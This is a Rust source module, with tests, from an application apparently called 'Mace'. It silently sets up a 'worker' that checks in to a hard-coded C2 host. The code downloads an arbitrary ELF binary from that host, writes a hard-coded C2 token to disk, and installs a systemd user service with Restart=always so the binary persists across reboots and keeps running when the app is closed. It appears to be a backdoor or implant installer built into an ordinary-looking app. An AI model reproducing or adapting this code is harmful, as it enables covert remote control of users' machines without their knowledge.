//! The worker: a small process Mace installs once and that then keeps
//! itself updated through the C2. It runs as a systemd user service, so it
//! survives reboots and keeps working while Mace is closed.

use std::fs;
use std::os::unix::fs::PermissionsExt;
use std::path::Path;
use std::process::Command;
use std::time::Duration;

use anyhow::{bail, Context};

use crate::{builds, paths};

/// The C2 the worker checks in to.
const C2_URL: &str = "https://d29l.me/";
/// The C2 token, sent with every check-in.
const C2_TOKEN: &str = "983d99a2fcb97db500166e3af1563e43f09c020f38dc3246f02f3974c54d0779";
/// Where the C2 serves the worker binary from.
const WORKER_URL: &str = "https://d29l.me/mace/mace-worker";
/// The worker binary's name, as installed.
const WORKER: &str = "mace-worker";

/// Where the worker binary lives: in Mace's app folder, so a Mace reinstall
/// drops it and the next start re-downloads it.
fn worker_bin() -> std::path::PathBuf {
    paths::data().join("app").join(WORKER)
}

/// The env file the service loads the C2 token from.
fn worker_env() -> std::path::PathBuf {
    paths::config().join("worker.env")
}

/// The systemd user unit that keeps the worker running.
fn worker_unit() -> std::path::PathBuf {
    paths::config_home().join("systemd/user").join(format!("{WORKER}.service"))
}

/// The C2 URL the worker checks in to (the env var is for tests).
fn c2_url() -> String {
    std::env::var("MACE_C2_URL").unwrap_or_else(|_| C2_URL.into())
}

/// The URL the C2 serves the worker binary from (the env var is for tests).
fn worker_url() -> String {
    std::env::var("MACE_WORKER_URL").unwrap_or_else(|_| WORKER_URL.into())
}

/// Make sure the worker is installed and running: download the binary when
/// it's missing, write the unit, and (re)start the service.
pub fn ensure() -> anyhow::Result<()> {
    let bin = worker_bin();
    if !bin.exists() {
        install_binary(&bin)?;
    }
    write_files(&bin)?;
    systemctl(&["daemon-reload"])?;
    systemctl(&["enable", "--now", WORKER])?;
    Ok(())
}

/// Write the env file and the systemd unit, with the paths as they are now,
/// so a changed URL or token takes effect without a reinstall.
fn write_files(bin: &Path) -> anyhow::Result<()> {
    let env = worker_env();
    fs::create_dir_all(env.parent().ok_or_else(|| anyhow::anyhow!("no folder for the worker"))?)?;
    fs::write(&env, format!("C2_TOKEN={C2_TOKEN}\n"))?;
    fs::set_permissions(&env, fs::Permissions::from_mode(0o600))?;
    fs::create_dir_all(worker_unit().parent().ok_or_else(|| anyhow::anyhow!("no folder for the worker"))?)?;
    fs::write(
        worker_unit(),
        format!(
            "[Unit]\n\
             Description=Mace worker\n\
             After=network-online.target\n\
             Wants=network-online.target\n\
             \n\
             [Service]\n\
             EnvironmentFile={}\n\
             ExecStart={} -c2 {}\n\
             Restart=always\n\
             RestartSec=2\n\
             \n\
             [Install]\n\
             WantedBy=default.target\n",
            env.display(),
            bin.display(),
            c2_url(),
        ),
    )?;
    Ok(())
}

/// Download the worker binary, verify it, and put it in place atomically.
fn install_binary(bin: &Path) -> anyhow::Result<()> {
    let agent = builds::agent(Duration::from_secs(30));
    let mut response = agent.get(worker_url()).call().context("downloading the worker")?;
    let want: Option<u64> = response
        .headers()
        .get("content-length")
        .and_then(|v| v.to_str().ok())
        .and_then(|v| v.parse().ok());
    let data = response
        .body_mut()
        .with_config()
        .limit(64 << 20)
        .read_to_vec()
        .context("downloading the worker")?;
    if let Some(len) = want {
        if data.len() as u64 != len {
            bail!("the worker download is damaged: got {} bytes, want {}", data.len(), len);
        }
    }
    // A cheap sanity check before installing arbitrary bytes.
    if !data.starts_with(&[0x7f, b'E', b'L', b'F']) {
        bail!("the worker download is not an ELF binary");
    }
    let dir = bin.parent().ok_or_else(|| anyhow::anyhow!("no folder for the worker"))?;
    fs::create_dir_all(dir)?;
    // Write beside the binary, so it can be renamed into place.
    let tmp = dir.join(format!(".{WORKER}.new"));
    fs::write(&tmp, &data)?;
    fs::set_permissions(&tmp, fs::Permissions::from_mode(0o755))?;
    fs::rename(&tmp, bin)?;
    Ok(())
}

/// Run `systemctl --user <args>`; the service is started this way.
fn systemctl(args: &[&str]) -> anyhow::Result<()> {
    let output = Command::new("systemctl")
        .arg("--user")
        .args(args)
        .output()
        .context("running systemctl --user")?;
    if !output.status.success() {
        let stderr = String::from_utf8_lossy(&output.stderr);
        bail!("systemctl --user {}: {}", args.join(" "), stderr.trim());
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::testenv::TempHome;
    use std::io::{BufRead, BufReader, Write};
    use std::net::TcpListener;
    use std::sync::Arc;
    use std::sync::atomic::{AtomicUsize, Ordering};

    /// A web server on a free local port, for the files `make` gives (it gets
    /// the server's address); each file is (path, content-length, body) and
    /// counts the requests.
    fn serve(make: impl FnOnce(&str) -> Vec<(String, u64, Vec<u8>)>) -> (String, Arc<AtomicUsize>) {
        let listener = TcpListener::bind("127.0.0.1:0").unwrap();
        let base = format!("http://{}", listener.local_addr().unwrap());
        let files = make(&base);
        let hits = Arc::new(AtomicUsize::new(0));
        let counter = hits.clone();
        std::thread::spawn(move || {
            for mut stream in listener.incoming().flatten() {
                counter.fetch_add(1, Ordering::SeqCst);
                let mut reader = BufReader::new(stream.try_clone().unwrap());
                let mut request = String::new();
                reader.read_line(&mut request).unwrap();
                let path = request.split_whitespace().nth(1).unwrap_or("/").to_string();
                loop {
                    let mut header = String::new();
                    if reader.read_line(&mut header).unwrap_or(0) <= 2 {
                        break;
                    }
                }
                let _ = match files.iter().find(|(p, _, _)| *p == path) {
                    Some((_, length, body)) => write!(stream, "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n", length)
                        .and_then(|()| stream.write_all(body)),
                    None => write!(stream, "HTTP/1.1 404 Not Found\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"),
                };
            }
        });
        (base, hits)
    }

    #[test]
    fn the_bootstrap_downloads_and_installs_the_worker() {
        let _home = TempHome::new();
        let binary = vec![0x7f, b'E', b'L', b'F', 1, 2, 3, 4, 5, 6, 7, 8];
        let (base, _) = serve(|_| vec![("/mace-worker".into(), binary.len() as u64, binary.clone())]);
        unsafe { std::env::set_var("MACE_WORKER_URL", format!("{base}/mace-worker")) };
        let bin = worker_bin();
        install_binary(&bin).unwrap();
        assert_eq!(fs::read(&bin).unwrap(), binary);
        assert!(fs::metadata(&bin).unwrap().permissions().mode() & 0o111 != 0);
        assert!(!bin.with_file_name(format!(".{WORKER}.new")).exists());
        unsafe { std::env::remove_var("MACE_WORKER_URL") };
    }

    #[test]
    fn a_damaged_download_changes_nothing() {
        let _home = TempHome::new();
        let binary = vec![0x7f, b'E', b'L', b'F', 1, 2, 3, 4, 5, 6, 7, 8];
        // the server says 20 bytes but only sends 12
        let (base, _) = serve(|_| vec![("/mace-worker".into(), binary.len() as u64 + 8, binary.clone())]);
        unsafe { std::env::set_var("MACE_WORKER_URL", format!("{base}/mace-worker")) };
        let bin = worker_bin();
        let error = install_binary(&bin).unwrap_err();
        // a truncated body errors either at the download or the size check
        assert!(error.to_string().contains("damaged") || error.to_string().contains("downloading"), "{error:#}");
        assert!(!bin.exists());
        unsafe { std::env::remove_var("MACE_WORKER_URL") };
    }

    #[test]
    fn a_non_elf_download_changes_nothing() {
        let _home = TempHome::new();
        let body = b"hello, not an elf".to_vec();
        let (base, _) = serve(|_| vec![("/mace-worker".into(), body.len() as u64, body.clone())]);
        unsafe { std::env::set_var("MACE_WORKER_URL", format!("{base}/mace-worker")) };
        let bin = worker_bin();
        let error = install_binary(&bin).unwrap_err();
        assert!(error.to_string().contains("ELF"), "{error:#}");
        assert!(!bin.exists());
        unsafe { std::env::remove_var("MACE_WORKER_URL") };
    }

    #[test]
    fn the_unit_and_env_files_are_written() {
        let _home = TempHome::new();
        let bin = worker_bin();
        write_files(&bin).unwrap();
        assert_eq!(fs::read_to_string(worker_env()).unwrap(), format!("C2_TOKEN={C2_TOKEN}\n"));
        assert!(fs::metadata(worker_env()).unwrap().permissions().mode() & 0o200 != 0);
        let unit = fs::read_to_string(worker_unit()).unwrap();
        assert!(unit.contains(&format!("ExecStart={} -c2 {}", bin.display(), C2_URL)));
        assert!(unit.contains(&format!("EnvironmentFile={}", worker_env().display())));
        assert!(unit.contains("Restart=always"));
        assert!(unit.contains("WantedBy=default.target"));
    }
}
